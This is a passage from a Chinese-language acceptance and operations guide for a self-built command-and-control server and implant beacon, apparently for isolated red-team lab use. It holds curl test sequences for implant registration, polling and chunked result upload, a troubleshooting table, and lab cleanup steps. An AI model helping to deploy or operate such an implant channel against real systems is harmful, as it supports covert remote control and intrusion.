post "/result" "$(jq -nc --arg sid "$SID" --arg tid "$TID2" '{v:1,type:"result",sid:$sid,tid:$tid,seq:0,total:2,enc:"b64",ts:1797897617200,rc:0,err:"E_OK",data:"Q1NLRg=="}')" ack_f0.json
jq -e '.type=="ack" and .data.received_chunks==1 and .data.total==2' ack_f0.json

# 第 2 片 → HTTP 200 + received=true,task_state=completed
post "/result" "$(jq -nc --arg sid "$SID" --arg tid "$TID2" '{v:1,type:"result",sid:$sid,tid:$tid,seq:1,total:2,enc:"b64",ts:1797897617240,rc:0,err:"E_OK",data:"TFdQ"}')" ack_f1.json
jq -e '.type=="ack" and .data.received==true and .data.task_state=="completed"' ack_f1.json

# 操作端任务：result_bytes=7，result_sha256 为 CSKFLWP 的 SHA-256
get "/operator/tasks/$TID2" task2_view.json
jq -e '.task.state=="completed" and .task.result_bytes==7 and .task.result_sha256=="60007b95080227bbf1aa94f619a08c9cc8c8fa76673f550bee372a9008c94064" and .result.enc=="b64"' task2_view.json

# 幂等：完成后重复第 2 片 → HTTP 200 + ack 实际终态（不重复执行）
post "/result" "$(jq -nc --arg sid "$SID" --arg tid "$TID2" '{v:1,type:"result",sid:$sid,tid:$tid,seq:1,total:2,enc:"b64",ts:1797897617240,rc:0,err:"E_OK",data:"TFdQ"}')" ack_f1_dup.json
jq -e '.type=="ack" and .data.received==true and .data.task_state=="completed"' ack_f1_dup.json
```

```bash
# A9：不带 Authorization 调 /register → HTTP 401 + WWW-Authenticate + error 信封 rc=4/E_AUTH
curl -sS --cacert "$CA" -D headers401.txt -o resp401.json -w 'HTTP %{http_code}\n' \
  -H 'Content-Type: application/json; charset=utf-8' \
  --data-binary '{"v":1,"implant_id":"imp-lab-0001","hostname":"lab-win01","username":"labuser","os":"windows","arch":"x64","pid":4321}' \
  "$BASE/register"
grep -i '^www-authenticate:' headers401.txt
jq -e '.type=="error" and .rc==4 and .err=="E_AUTH" and (.data|type=="string")' resp401.json

# A13：请求体超过 MAX_FRAME（1048576 字节）→ HTTP 413 + error 信封 rc=3/E_FRAME
head -c 1100000 /dev/zero > oversize.bin
curl -sS --cacert "$CA" -D headers413.txt -o resp413.json -w 'HTTP %{http_code}\n' \
  "${AUTH[@]}" "${JSON[@]}" --data-binary @oversize.bin "$BASE/register"
jq -e '.type=="error" and .rc==3 and .err=="E_FRAME"' resp413.json

# A14：不存在且格式合法的任务 ID → HTTP 404 + error 信封 rc=1/E_NOT_FOUND
get "/operator/tasks/0000000000000000" resp404.json
jq -e '.type=="error" and .rc==1 and .err=="E_NOT_FOUND"' resp404.json

# A15：先重新注册复位轮询间隔，再发带 UTF-8 BOM 的 JSON → HTTP 400 + E_JSON
post "/register" '{"v":1,"implant_id":"imp-lab-0001","hostname":"lab-win01","username":"labuser","os":"windows","arch":"x64","pid":4321,"interval":60,"jitter":20}' register4.json >/dev/null
printf '\xef\xbb\xbf{"v":1,"type":"beacon","sid":"%s","tid":"","seq":0,"total":1,"enc":"json","ts":1797897616000,"data":{"status":"idle"}}' "$SID" > bom.json
curl -sS --cacert "$CA" "${AUTH[@]}" "${JSON[@]}" --data-binary @bom.json \
  -o resp_bom.json -w 'HTTP %{http_code}\n' "$BASE/poll"
jq -e '.type=="error" and .rc==3 and .err=="E_JSON"' resp_bom.json

# 非 JSON 媒体类型 → HTTP 400 + E_TYPE
curl -sS --cacert "$CA" "${AUTH[@]}" -H 'Content-Type: text/plain' --data-binary "$BEACON" \
  -o resp_type.json -w 'HTTP %{http_code}\n' "$BASE/poll"
jq -e '.type=="error" and .rc==3 and .err=="E_TYPE"' resp_type.json
```

```bash
# A17：不提供测试 CA 的 curl（在导入 01 信任库前执行；若 curl 使用 Schannel 原生存储且已导入测试 CA，先移除或换用未受信的测试 CA）
curl -sS -o /dev/null -w 'HTTP %{http_code}\n' "$BASE/healthz"
echo "curl rc=$?"   # 期望 60（或 35/77），无 HTTP 状态码

# A16/A12 说明：
# - A16 在另一受控会话（已导出同一 CSKF_AUTH_TOKEN）运行 01 循环模式，停止/恢复服务端观察 beacon.jsonl；
#   该断言依赖 95 服务端可用，不能用 healthz 探针代替。
# - A12 需在启动 95 时临时把 lease_seconds 设为 3，等待任务 expired 后补发 result；按 95 卡配置与日志执行。
# - A6/A8 的 result 也可由 01 卡自动回传（仅单分片）；A8 两片 result 用本 curl 序列验证。
```

## 8. 常见失败与排查

| 现象与判定依据 | 可能原因 | 处理 |
| --- | --- | --- |
| 证书不受信：01 日志 `register.error`/`poll.error` 且退出 3（`E_VERIFY`）；02 退出 3（`E_VERIFY`，WinINet 12045/12038/12037 等）；curl 退出 60（或 35、77），无 HTTP 状态码 | 未把 `<TLS_CA>` 导入 01 的系统信任库；`<C2_HOST>` 与证书 SAN 不一致（`127.0.0.1` 需 `IP:127.0.0.1`）；证书过期或系统时间不对；TLS 被中间设备替换 | 用 `openssl verify -CAfile ./certs/ca.crt -purpose sslserver ./certs/server.crt` 核对；用 `openssl x509 -in ./certs/server.crt -noout -subject -ext subjectAltName` 核对 SAN；为 01 导入 `./certs/ca.crt` 到 `Cert:\CurrentUser\Root`；为 curl/02 指定 `--cacert`/`CSKF_TLS_CA=./certs/ca.crt`。不要用 `-k`/`<INSECURE>` 掩盖配置错误；若必须在隔离靶场临时使用，按 D04 第 9.4 节记录并在结束后轮换令牌、删除证书 |
| 超时：01 日志 `poll.error` 的 `err=E_TIMEOUT`、`rc=2`，连续失败后退出 2；curl 退出 28；长轮询无响应 | 服务端未启动或监听地址/端口不对；防火墙丢包；长轮询 `?wait=30` 超过 curl `--max-time`；任务租约过期后迟到结果得到 409 `E_TIMEOUT` | 确认 `netstat`/`ss` 显示 `<C2_PORT>` 正在监听且地址为 `<LISTEN_HOST>`；确认 curl 的 `--max-time` 大于 `wait` 秒数；服务端长轮询写超时建议 40 秒（D04 第 1.5 节）；区分“客户端本地超时”（无 HTTP 响应，退出码 2）与“租约过期”（HTTP 409，`error` 信封 `rc=2`、`err=E_TIMEOUT`）；分片重组 120 秒超时只置任务 `failed`（`task.rc=2`、`task.err=E_TIMEOUT`），不要按 409 排查 |
| 分片失败：`/result` 返回 409 `E_FRAG`；或 01 收到多分片 `task` 退出 3 `E_FRAG`；或只收到 202 误判失败 | 分片 `seq`/`total` 越界（`total` 须 1–1024，`seq` 须 0–`total`−1）；`enc="json"` 却 `total>1`；各片 `total`/`enc`/`rc`/`err`/`v`/`type` 不一致；重复 `seq` 内容不同；累计超过 64 MiB；把 202 当作失败；01 卡只支持单分片 | 按 D03 第 5 节对齐各片头部字段，`b64` 每片独立编码并带 `=` 填充；`seq` 从 0 连续到 `total`−1，可乱序但收齐才交付；202 + `ack.data={"received_chunks":n,"total":m}` 表示部分确认，继续发剩余片；收齐后 200 + `received:true`/`task_state`；01 卡只发单分片，多分片用 R-C2X-131 或本文 A8 的 curl 验证 |
| 字符集/BOM：`/poll` 或 `/result` 返回 400 `E_JSON`；或 400 `E_TYPE`；01 读取配置退出 3 `E_JSON` | 请求体带 UTF-8 BOM、非 UTF-8、重复键、`NaN`/`Infinity`、顶层非对象、空请求体；`Content-Type` 不是 JSON；PowerShell 5 的 `Out-File` 默认 UTF-16LE 或带 BOM | 用 UTF-8 无 BOM 保存配置与脚本；PowerShell 7 用 `-Encoding utf8NoBOM`，跨版本可用 `[IO.File]::WriteAllText($p,$s,[Text.UTF8Encoding]::new($false))`；用 `jq -e . file.json` 校验；curl 用 `--data-binary`；检查文件头不是 `EF BB BF`；`Content-Type` 用 `application/json; charset=utf-8` 或 `application/json;charset=utf-8` |
| 401 鉴权失败：`error` 信封顶层 `rc=4`、`err="E_AUTH"`；01 退出 4；带有效令牌访问他人任务得 401 `E_PERM` | 服务端与客户端令牌不一致；`Authorization` 头缺失、不是 `Bearer <token>`（多个空格或缺少空格）；令牌长度/字符集不符；使用了已轮换的旧令牌；`sid` 未注册或与令牌不匹配 | 确认两端读取同一 `<AUTH_TOKEN>` 环境变量或同一未入库配置；令牌长度 16–256、字符集 `[A-Za-z0-9._~-]`；检查请求头格式；不要从命令行传令牌；检查服务端 `auth.fail` WARN 日志（不打印令牌原文）；重新注册得到 `sid`；令牌轮换后同步更新所有参与进程 |
| 429 限流：`/poll` 返回 429、`Retry-After` 有值、`error` 信封 `rc=2`、`err="E_RATE_LIMIT"`；01 日志 `poll.rate_limited` | 同一 `sid` 两次 `/poll` 到达间隔小于 `poll_min_gap_s=max(1,floor(interval/2))`（`interval=60` 时 30 秒）；客户端用长轮询代替休眠或紧循环重试；多个客户端共用同一 `sid` | 按 `Retry-After` 等待，并按 `interval ×（1 ± jitter/100）` 休眠（默认 60 秒 × 80%–120%）；同一 `sid` 只保留一个轮询者；验收脚本可在 `register` 中把 `interval` 设为合法的小值（如 4，使最小间隔为 2 秒）或重新 `register` 复位 `last_poll_at`；不要用缩短等待硬冲破限流 |
| 端口占用：服务端启动失败，报 `bind: address already in use`、“通常每个套接字地址只允许使用一次”或 `EADDRINUSE`；客户端连接被拒 | 上一次 95、探针、nginx 或本地模拟进程仍在监听；`<C2_PORT>`/`<PORT>` 与系统或其他实验冲突；同机同时跑重定向器与 95 用了同一端口 | 用 `netstat -ano | findstr ":8443"`（Windows）或 `ss -ltnp | grep ":8443"`（Linux）查 PID，只结束自建进程（`taskkill /PID <TARGET_PID> /F` 或 `kill <TARGET_PID>`）；换用空闲端口时同步修改服务端、客户端 `c2_port`、curl `BASE`，重定向器端口用 `<PORT>` 且避免与 95 同端口；证书 SAN 与端口无关，无需重签 |
| 防火墙或代理拦截：连接超时或拒绝；01/02 走了系统代理；`curl` 直连正常但植入体失败 | 隔离靶场防火墙未放行入站 `<C2_PORT>`，或只允许回环以外的错误网卡；01 使用 `WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY`（Windows 8.1+ 读取系统/用户代理），02 使用 `INTERNET_OPEN_TYPE_PRECONFIG`；系统代理把私网目标送进代理；`<LISTEN_HOST>` 绑定到不可达网卡 | 先确认服务端监听地址与客户端目标一致（默认回环 `127.0.0.1` 通常绕过代理）；检查 `netsh winhttp show proxy` 与 WinINet 代理设置；必要时在隔离靶场临时放行最小范围（仅靶场网段到 `<C2_PORT>`）的入站规则，结束后删除规则；01 若需强制直连，按 01 卡说明改为 `WINHTTP_ACCESS_TYPE_NO_PROXY`（改源码后重编译）；02 可按卡内说明改为 `INTERNET_OPEN_TYPE_DIRECT`；不要把监听改成 `0.0.0.0` 后忘记清理 |
| 404 未找到：`error` 信封 `rc=1`、`err="E_NOT_FOUND"`；01 `/poll` 遇到 404 后清空 `sid` 并重注册，连续 5 次仍 404 退出 1 | 路径缺少 `<URI>` 前缀或拼成 `//`；`sid` 未注册、已 `closed`；`tid` 不存在或格式不是 16 位小写十六进制；访问了 D04 之外的路径 | 核对客户端 `<URI>` 默认 `/api/v1` 与端点后缀；确认先调 `/register` 再 `/poll`；`sid`/`tid` 只用 16 位小写十六进制；检查操作端是否误用了旧路径（D04 第 7 节为 `/operator/tasks`、`/operator/sessions`、`/operator/tasks/<TASK_ID>`、`/healthz`）；若 95 重启后清空了内存会话，重新注册即可 |

## 9. 清理与回滚

按 [隔离靶场与证据规范.md](隔离靶场与证据规范.md)（D17，已交付）的快照与证据规范执行；原始输出如需留存，按 D17 的脱敏与证据级别要求处理，不提交证书、私钥、令牌、日志与测试数据。D04 第 16 节的最小清理集合如下（目标流程，未在隔离靶场执行）：

1. **停止进程与检查端口**：前台运行的 95/探针/01/02/联调脚本用 Ctrl+C 正常停止（01 记 `beacon.stop` 退出 0；02 记 `shutdown` 退出 0）；确认进程已退出，检查 `<C2_PORT>` 与重定向器 `<PORT>` 不再监听或连接：

   ```bash
   netstat -ano | findstr ":8443"        # Windows：期望无输出
   ss -ltnp | grep ":8443"               # Linux：期望无输出
   tasklist | findstr /I "HTTP轮询WinHTTP beacon_wininet c2server healthz_probe"   # 期望无残留
   ```

   只结束自建进程：`taskkill /IM HTTP轮询WinHTTP.exe /F`、`taskkill /IM beacon_wininet.exe /F`、`taskkill /IM c2server.exe /F`、`taskkill /IM healthz_probe.exe /F`（或按端口查到的 PID 使用 `taskkill /PID <TARGET_PID> /F`）；Linux 用 `kill <TARGET_PID>`。不要按名称误杀他人进程。

2. **删除测试证书与信任库条目**：确认路径只指向本次靶场目录后删除：`./certs/ca.crt`、`./certs/ca.crt.key`、`./certs/ca.crt.srl`、`./certs/server.crt`、`./certs/server.crt.csr`、`./certs/server.key`（即 `<TLS_CA>`、`<TLS_CA>.key`、`<TLS_CA>.srl`、`<TLS_CERT>`、`<TLS_CERT>.csr`、`<TLS_KEY>`），并清理 `tls_pin_sha256` 配置。若为 01 导入了测试 CA，从当前用户 Root 存储移除该测试证书，并确认无残留：

   ```powershell
   Get-ChildItem Cert:\CurrentUser\Root | Where-Object { $_.Subject -eq 'CN=CSKF Lab Root CA' } | Remove-Item
   Get-ChildItem Cert:\CurrentUser\Root | Where-Object { $_.Subject -eq 'CN=CSKF Lab Root CA' }   # 期望无输出
   ```

   也可用 `certutil -user -delstore Root <CA 指纹>`（只删除本次测试 CA 的指纹）。验证清理后 `curl --cacert ./certs/ca.crt https://127.0.0.1:8443/api/v1/healthz` 因证书文件不存在或服务关闭而失败。

3. **删除测试数据、日志与临时文件**：删除 `beacon.jsonl`、`cskf.json`（如含令牌立即删除并轮换）、`register.json`、`register2.json`、`register3.json`、`register4.json`、`poll.out`、`task.json`、`task2.json`、`task_created.json`、`task2_created.json`、`ack_single.json`、`ack_f0.json`、`ack_f1.json`、`ack_f1_dup.json`、`task_view.json`、`task2_view.json`、`sessions.json`、`headers429.txt`、`headers401.txt`、`headers413.txt`、`resp429.json`、`resp401.json`、`resp413.json`、`resp404.json`、`resp_bom.json`、`resp_type.json`、`bom.json`、`oversize.bin`、`healthz_probe.go`、`HTTP轮询WinHTTP.exe`、`HTTP轮询WinHTTP.obj`、`beacon_wininet.exe`、`beacon_wininet.obj`、`c2server.exe` 等实验文件。服务端持久化数据按 95 卡/ D04 第 16 节清空：内存实现随进程退出清空；文件或 SQLite 实现删除测试库文件，或执行 `DELETE FROM results; DELETE FROM tasks; DELETE FROM sessions;` 后确认重启 `/operator/sessions` 为空、`/poll` 返回 204。

4. **吊销/轮换令牌**：清除当前会话变量（Bash `unset CSKF_AUTH_TOKEN`；PowerShell `Remove-Item Env:CSKF_AUTH_TOKEN`），删除任何含令牌的未入库配置文件与终端记录；v1 不提供 HTTP 吊销端点，停服后销毁旧令牌并在下次实验重新生成即等效吊销；若 95 实现提供令牌文件，删除或替换该文件。检查日志与 curl 记录中只出现 `***` 或长度，不出现令牌原文。

5. **可选组件与系统改动回滚**：停止并删除 97 的临时 nginx 配置/监听规则、100 的测试 Worker/路由与部署产物、69 的 stage2 文件与哈希校验记录；删除为本实验添加的 hosts 映射、防火墙规则（例如 `Remove-NetFirewallRule -DisplayName 'CSKF-Lab-<C2_PORT>'`）、代理设置与任何计划任务/注册表/服务项（可选卡 144 自清理失败时按卡内回滚记录处理）。确认没有修改生产或公共信任库。

6. **快照恢复与复验**：优先把靶机与网络恢复到实验前快照；没有快照时逐项核对：新会话中 `CSKF_*` 环境变量不存在（Bash `env | grep '^CSKF_'` 无输出；PowerShell `Get-ChildItem Env:CSKF_*` 无输出）、`<C2_PORT>` 无监听、Root 存储无 `CSKF Lab Root CA`、`./certs` 与日志/数据文件已删除、`healthz` 请求失败、仓库无证书/私钥/日志/编译产物残留。若曾使用 `<INSECURE>`/`-k`，确认相关配置未进入模板或脚本，并已完成令牌轮换。

## 10. 来源与许可

### 库内文件

- [数据契约](../数据契约.md)：目录和写入边界、命令卡与代码卡格式、出处与许可写法。
- [写作规范](../写作规范.md)：写法与注释要求。
- [公共约定](公共约定.md)（R-C2X-D02）：占位符、配置注入、日志字段、退出码与短码。
- [协议与帧格式约定](../../知识库/网络流量/控制通道与远程任务/代码卡/协议与帧格式约定.md)（R-C2X-D03）：信封字段、编码、分片与非法帧处理。
- [server/API契约.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/API契约.md)（R-C2X-D04）：`/register`、`/poll`、`/result`、`/operator/*`、`/healthz`、TLS 与自签证书、curl 自检序列与清理。
- [协议差异对照与对齐表.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md)：95/96 与 01/145 在路径、Bearer、`<URI>`、租约/重投、`?wait=`、429、分片重组、operator `/api/*` 上的逐项差异、D03/D04 目标值与修改建议，以及 129 的 16 字节二进制信封过渡说明；2026-12-24，文档核对。
- [implant/植入体整合.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/植入体整合.md)（R-C2X-147）：把 130/131/143/144 的独立 `main`/`Config`/`JsonParser` 收敛为统一入口的胶水卡；2026-12-24，文档核对。
- [beacon/HTTP轮询WinHTTP.md](../../知识库/网络流量/控制通道与远程任务/代码卡/beacon/HTTP轮询WinHTTP.md)（R-C2X-01）：WinHTTP 轮询骨架、构建命令、退出码与退避行为。
- [beacon/HTTPS会话WinINet.md](../../知识库/网络流量/控制通道与远程任务/代码卡/beacon/HTTPS会话WinINet.md)（R-C2X-02）：WinINet HTTPS 会话封装、证书校验与 `--once` 单次验收。
- [隔离靶场与证据规范.md](隔离靶场与证据规范.md)（R-C2X-D17）：靶场快照、证据留存、脱敏与恢复要求。
- [控制通道与远程任务代码卡 README](../../知识库/网络流量/控制通道与远程任务/代码卡/README.md)、[控制通道与远程任务 README](../../知识库/网络流量/控制通道与远程任务/README.md)、[server README](../../知识库/网络流量/控制通道与远程任务/代码卡/server/README.md)、[implant README](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/README.md)、[免杀与终端规避代码卡 README](../../知识库/检测响应/免杀与终端规避/代码卡/README.md)：目录导航。
- [RED-C2X-HANDOFF.md](../../RED-C2X-HANDOFF.md)：R-C2X-D08 需求行、组装配方表与组装工作流。

第 3 节列出的核心链路与可选组件卡文件均已交付（证据状态均为“文档核对”），不再有仅存计划路径的待交付卡；其中 95/96/145 与 D03/D04 的协议差异见对齐表，端到端断言仍未在隔离靶场执行。

### 官方文档与标准（已联网核对，取得日期 2026-12-22）

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| OpenSSL 3.5 `openssl-req` | <https://docs.openssl.org/3.5/man1/openssl-req/> | `-x509`、`-newkey`、`-keyout`、`-out`、`-subj`、`-addext`、`-days`；`-noenc` 为当前推荐，`-nodes` 自 3.0 起弃用；`-x509` 隐含 `-new`，3.2 起默认生成 X.509 v3 |
| OpenSSL 3.5 `openssl-x509` | <https://docs.openssl.org/3.5/man1/openssl-x509/> | `-req`、`-CA`、`-CAkey`、`-CAcreateserial`、`-copy_extensions copy`、`-days`、`-sha256`、`-out`、`-noout`、`-subject`、`-fingerprint`；`-copy_extensions copy` 复制 CSR 中的扩展 |
| OpenSSL 3.5 `openssl-verify` | <https://docs.openssl.org/3.5/man1/openssl-verify/> | `-CAfile`、`-purpose sslserver` 与证书链校验输出 |
| curl 手册页 | <https://curl.se/docs/manpage.html> | `--cacert <file>`（PEM CA 文件，可含多个 CA）、`--capath`、`--connect-timeout`、`-f/--fail`（HTTP 400 及以上以退出码 22 失败且不输出响应体）、`--fail-with-body`；`--cacert` 在 Schannel 构建自 7.60.0 起支持，`--ca-native` 自 8.2.0 起可用 |
| curl libcurl 错误码 | <https://curl.se/libcurl/c/libcurl-errors.html> | 退出码 0（`CURLE_OK`）、6（无法解析主机）、7（无法连接）、28（操作超时）、35（SSL/TLS 握手错误）、51/60（对端证书校验失败，7.62.0 起统一为 60）、52（服务器无响应）、56（接收数据失败）、58（本地客户端证书问题）、77（读取 CA 证书文件失败） |
| OpenSSL Downloads | <https://www.openssl.org/source/>（版本基线转引 D02/D04，本次未重新抓取） | OpenSSL 3.5 LTS 等维护分支与 Apache-2.0 许可说明 |

说明：官方文档核对覆盖 curl 退出码与 `--cacert`、OpenSSL 3.x 生成与校验自签证书的选项用法；命令未在完整隔离靶场端到端运行，证据状态为“文档核对”。`openssl req -x509`、`openssl x509 -req` 与 `openssl verify` 的组合与 D04 第 9.5 节一致，D04 记录其在 OpenSSL 3.5.7 上做过语法与文件生成核对。

### 许可

本文为项目原创内容，采用 MIT 许可，编写日期 2026-12-22，状态与卡清单核对更新 2026-12-24。OpenSSL、curl、Go、Windows SDK、MSVC、jq、nginx 等工具名称、版本文档与标准编号归各自发布方所有，仅作出处标注；第三方组件的使用与分发遵守其原许可。示例中的 `sid`、`tid`、主机名、用户名、令牌占位、证书与时间戳均为虚构测试值，文中不含真实 C2 地址、真实域名、令牌、凭据与密钥。

取得日期：2026-12-22；状态核对：2026-12-24。
